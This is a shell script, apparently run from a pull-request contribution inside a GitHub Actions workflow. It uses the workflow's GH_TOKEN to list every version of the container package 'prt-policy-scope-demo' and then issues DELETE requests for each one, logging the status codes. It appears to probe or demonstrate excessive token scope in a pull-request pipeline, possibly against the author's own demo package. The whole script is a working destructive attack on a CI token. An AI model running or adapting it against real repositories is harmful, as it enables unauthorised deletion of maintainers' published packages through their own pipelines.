echo "PREVIEW_SCRIPT_RAN (contribution version)"
echo "AH_ACTOR=$GITHUB_ACTOR AH_EVENT=$GITHUB_EVENT_NAME AH_REPO=$GITHUB_REPOSITORY"
PKG=prt-policy-scope-demo
L1=$(curl -s -o /tmp/v1.json -w "%{http_code}" -H "Authorization: Bearer $GH_TOKEN" "https://api.github.com/user/packages/container/$PKG/versions")
L2=$(curl -s -o /tmp/v2.json -w "%{http_code}" -H "Authorization: Bearer $GH_TOKEN" "https://api.github.com/users/famhy206/packages/container/$PKG/versions")
echo "AH_LIST /user=$L1 /users=$L2"
F=/tmp/v1.json; [ "$L1" = "200" ] || F=/tmp/v2.json
IDS=$(python3 -c "import json;d=json.load(open('$F'));print(' '.join(str(v['id']) for v in d))" 2>/dev/null || echo "")
echo "AH_VERSIONS_BEFORE $(echo $IDS | wc -w)"
for ID in $IDS; do
  A=$(curl -s -o /dev/null -w "%{http_code}" -X DELETE -H "Authorization: Bearer $GH_TOKEN" "https://api.github.com/user/packages/container/$PKG/versions/$ID")
  B=$(curl -s -o /dev/null -w "%{http_code}" -X DELETE -H "Authorization: Bearer $GH_TOKEN" "https://api.github.com/users/famhy206/packages/container/$PKG/versions/$ID")
  echo "AH_DELETE $ID /user=$A /users=$B"
done
curl -s -o /tmp/v3.json -w "AH_LIST_AFTER=%{http_code}\n" -H "Authorization: Bearer $GH_TOKEN" "https://api.github.com/users/famhy206/packages/container/$PKG/versions"
echo "AH_VERSIONS_AFTER $(python3 -c "import json;print(len(json.load(open('/tmp/v3.json'))))" 2>/dev/null || echo unknown)"
